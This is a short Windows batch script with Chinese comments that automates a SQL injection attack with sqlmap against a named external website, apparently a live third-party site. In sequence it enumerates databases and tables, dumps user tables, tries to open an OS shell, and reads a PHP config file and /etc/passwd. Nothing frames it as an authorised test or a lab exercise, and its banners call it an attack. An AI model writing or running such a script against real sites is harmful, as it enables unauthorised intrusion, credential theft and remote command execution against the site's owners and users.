@echo off
REM 🎯 使用sqlmap进行自动化SQL注入利用 (Windows版本)

set TARGET=http://51cg1.com/index.php?p=1
set DB=web

echo ==================================
echo 🎯 SQLMAP自动化攻击
echo ==================================
echo 目标: %TARGET%
echo 数据库: %DB%
echo.

REM 1. 列出所有数据库
echo [1] 列出所有数据库...
sqlmap -u "%TARGET%" --batch --dbs

REM 2. 列出web数据库的所有表
echo.
echo [2] 列出%DB%数据库的表...
sqlmap -u "%TARGET%" --batch -D "%DB%" --tables

REM 3. 尝试导出User表
echo.
echo [3] 导出User表...
sqlmap -u "%TARGET%" --batch -D "%DB%" -T User --dump

REM 4. 尝试导出user表
echo.
echo [4] 导出user表...
sqlmap -u "%TARGET%" --batch -D "%DB%" -T user --dump

REM 5. 尝试获取shell
echo.
echo [5] 尝试获取OS shell...
sqlmap -u "%TARGET%" --batch --os-shell

REM 6. 读取配置文件
echo.
echo [6] 读取配置文件...
sqlmap -u "%TARGET%" --batch --file-read="/var/www/html/config.inc.php"
sqlmap -u "%TARGET%" --batch --file-read="/etc/passwd"

echo.
echo ==================================
echo ✅ sqlmap攻击完成
echo ==================================
pause
